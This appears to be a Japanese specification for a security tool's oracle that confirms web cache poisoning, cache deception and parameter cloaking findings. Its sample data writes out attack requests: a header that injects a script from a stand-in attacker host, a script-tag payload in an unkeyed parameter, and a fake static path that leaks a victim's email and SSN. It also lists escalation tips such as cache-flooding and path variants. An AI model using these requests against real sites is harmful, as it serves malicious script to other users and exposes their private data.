---
type: cache_poison
severity_cap: high
description: Web Cache Poisoning / Cache Deception の機械的判定基準。
  unkeyed input が cached response に反映され、第三者リクエストにも同じ汚染レスポンスが返ることを boolean 判定。
---

# Cache Poisoning / Deception Oracle

## 適用範囲

- **Web Cache Poisoning**: unkeyed header (X-Forwarded-Host, X-Original-URL 等) でレスポンスを汚染し、cache に保存される
- **Web Cache Deception**: `/profile.css` のような fake static path で動的レスポンスをキャッシュさせる
- **Parameter cloaking**: query string がキャッシュキーに含まれず unkeyed
- **Fat GET**: GET の body / Accept header / Cookie で cache がキーされない
- **HTTP method override poisoning**: `X-HTTP-Method-Override: POST` で GET の cache を汚染

## 前提データ (test_result.json)

```json
{
  "endpoint": "https://target.example.com/",
  "cache_indicator_headers": ["X-Cache", "CF-Cache-Status", "Age", "Via"],
  "baseline_clean": {
    "request": "GET /home HTTP/1.1\r\nHost: target.example.com\r\n",
    "response": {
      "status": 200,
      "headers": {"X-Cache": "MISS", "Age": "0"},
      "body": "<html>...legitimate...</html>",
      "body_hash": "abc123"
    }
  },
  "poison_inject": {
    "description": "X-Forwarded-Host attacker.com を inject、レスポンスに反映されるか確認",
    "request": "GET /home HTTP/1.1\r\nHost: target.example.com\r\nX-Forwarded-Host: attacker.com\r\n",
    "response": {
      "status": 200,
      "headers": {"X-Cache": "MISS"},
      "body": "<html><script src=\"https://attacker.com/inject.js\"></script>...</html>",
      "body_hash": "poisoned_hash_xyz",
      "reflects_attacker_value": true
    }
  },
  "poison_verify_third_party": {
    "description": "別 IP / 別セッションで同 URL を取得、汚染レスポンスが返るか",
    "request": "GET /home HTTP/1.1\r\nHost: target.example.com\r\n",
    "response": {
      "status": 200,
      "headers": {"X-Cache": "HIT", "Age": "5"},
      "body": "<html><script src=\"https://attacker.com/inject.js\"></script>...</html>",
      "body_hash": "poisoned_hash_xyz"
    }
  },
  "deception_probe": {
    "description": "/profile を /profile.css 偽装でキャッシュさせる (Cache Deception)",
    "request": "GET /profile.css HTTP/1.1\r\nHost: target.example.com\r\nCookie: session=victim_session\r\n",
    "response": {
      "status": 200,
      "headers": {"X-Cache": "MISS", "Cache-Control": "public, max-age=86400"},
      "body": "{\"email\":\"victim@example.com\",\"ssn\":\"...\"}",
      "body_hash": "deception_hit_hash"
    }
  },
  "deception_verify": {
    "description": "別ユーザ (attacker) が同 URL を取得、victim データが返るか",
    "request": "GET /profile.css HTTP/1.1\r\nHost: target.example.com\r\n",
    "response": {
      "status": 200,
      "headers": {"X-Cache": "HIT", "Age": "10"},
      "body": "{\"email\":\"victim@example.com\",\"ssn\":\"...\"}"
    }
  },
  "param_cloak_probe": {
    "description": "?utm_source=attacker のような cache でキーされない param で payload",
    "request": "GET /home?utm_source=<script>alert(1)</script> HTTP/1.1\r\n",
    "response": {"body": "<html>...<meta name='utm' content='<script>...'>...", "reflected_in_body": true}
  },
  "param_cloak_verify": {
    "request": "GET /home HTTP/1.1\r\n",
    "response": {"headers": {"X-Cache": "HIT"}, "body": "<html>...still has the script..."}
  }
}
```

## required_signals (Category 別、いずれか 1 つで confirmed)

### Category A: Unkeyed Header Poisoning

#### signal-A1: poison_persists_to_third_party
- **evaluator**: `response_hash_diff` + `header_grep`
- **criterion**:
  - `poison_inject.response.reflects_attacker_value == true`
  - AND `poison_verify_third_party.response.body_hash == poison_inject.response.body_hash`
  - AND `poison_verify_third_party.response.headers["X-Cache"] == "HIT"` (cache から返却)
- **false_positive_guards**:
  - baseline_clean の body_hash と poisoned hash が異なる (= 注入成功)
  - 別 path (`GET /other`) は汚染されていない (= 当該 cache key のみ汚染)
  - 数分後に再取得しても同じ poisoned hash (= 永続的 cache 汚染、ephemeral でない)

### Category B: Cache Deception (private data → public cache)

#### signal-B1: cross_user_private_data_via_static_extension
- **evaluator**: `body_grep` + `header_grep`
- **criterion**:
  - `deception_probe.response.body` に victim 固有 PII (email, SSN, internal_id) が含まれる
  - AND `Cache-Control: public` か `max-age > 0` か `Age > 0` (cache 化されている)
  - AND `deception_verify.response.body` が同じ victim PII を含む (異なる session で取得)
- **false_positive_guards**:
  - victim と attacker は **本当に異なるユーザ** (同 IP / 同 session でない)
  - `/profile` (拡張子なし) で同 victim session で取得した結果と body 一致 (= dynamic content が cache 化されたことの証明)

### Category C: Parameter Cloaking

#### signal-C1: unkeyed_param_persists_in_cache
- **evaluator**: `body_grep`
- **criterion**:
  - `param_cloak_probe.response.reflected_in_body == true`
  - AND `param_cloak_verify.response.headers["X-Cache"] == "HIT"`
  - AND `param_cloak_verify.response.body` に payload が含まれる (param 削除後でも)
- **false_positive_guards**:
  - 別 unkeyed param (例: `utm_medium`) では汚染されない (= 特定 param のみが unkeyed)
  - cache の TTL を確認 (`Age` header) で永続性を測定

## refutation_signals

### signal-r1: cache_key_includes_header
- **criterion**: `poison_verify_third_party.response.body_hash != poison_inject.response.body_hash`
  - = 別 client は clean レスポンスを受け取る (cache key に header が含まれている)

### signal-r2: cache_control_no_store
- **criterion**: deception_probe.response.headers["Cache-Control"] に `no-store|private|max-age=0`
  - = 動的データは cache されない設計

### signal-r3: vary_header_protects
- **criterion**: response に `Vary: X-Forwarded-Host` 等が含まれており、unkeyed header をキー化している

### signal-r4: static_extension_strict
- **criterion**: `/profile.css` が 404 または `/profile` と異なる handler を呼び出す (= path normalization 厳格)

### signal-r5: param_in_cache_key
- **criterion**: param_cloak_verify で `X-Cache: MISS` (= param がキーに含まれている)

## inconclusive_signals

### signal-i1: poison_temporary
- **criterion**: poison_inject 直後は汚染されるが 30 秒後には clean 復元
- **推奨 refine**: TTL 内に max throughput で要求し続けて cache を上書き、別 path で persistent な poisoning を狙う

### signal-i2: header_reflected_but_not_cached
- **criterion**: response に attacker value が反映されるが X-Cache: MISS のまま
- **推奨 refine**: `Cache-Control: public` を returns する別 endpoint を探す、または fake static extension で cache 強制

### signal-i3: deception_partial
- **criterion**: `/profile.css` が 200 を返すが victim data ではなく default response
- **推奨 refine**: `/profile;.css`, `/profile/.css`, `/profile.css?bypass` 等の path 変種を試行

### signal-i4: param_cloak_first_value_only
- **criterion**: `?param=A&param=B` で server が A のみ採用、cache key は両方含む → unkeyed effect なし
- **推奨 refine**: HPP (HTTP Parameter Pollution) で first/last value 採用差を狙う

## PoC 生成ヒント

| Category | PoC コア要素 |
|----------|------------|
| A: header poisoning | curl で X-Forwarded-Host injection → 30s 待機 → 別 IP / VPN から同 URL を取得して HIT 確認 |
| B: deception | victim session で `/profile.css` 取得 → 別 attacker session で同 URL → victim data が返ることを実証 |
| C: param cloak | utm_source / fbclid 等 unkeyed param に payload → cache HIT 確認 |

PoC で含めるべき要素:
- baseline (clean) の body_hash 計測
- poisoning の inject coordinates
- third-party verification (curl --resolve や VPN switching)
- TTL 計測 (`Age` header observation)
- cleanup 推奨 (本番なら poisoned cache の手動 invalidate を 報告書に記載)

## メトリクス記録

```json
{
  "oracle_metrics": {
    "by_vuln_type": {
      "cache_poison": {
        "oracle_applied": 0,
        "confirmed_by_category": {"A":0,"B":0,"C":0},
        "refuted": 0,
        "inconclusive": 0
      }
    }
  }
}
```

## tester 連携メモ

`advanced-tester` で CDN / cache layer 検出時:
1. baseline で `X-Cache: MISS` 観測 → 同 URL 再取得で `HIT` を確認 (cache 動作確認)
2. Category A (header injection) → Param Miner Burp ext 推奨
3. Category B (deception) → 認証必要 endpoint で fake extension
4. Category C (param cloak) → utm/fbclid/gclid 等 unkeyed candidates を順次

各 probe で **必ず別 IP / 別 session で third-party verify** すること (cache の permanency 証明)。
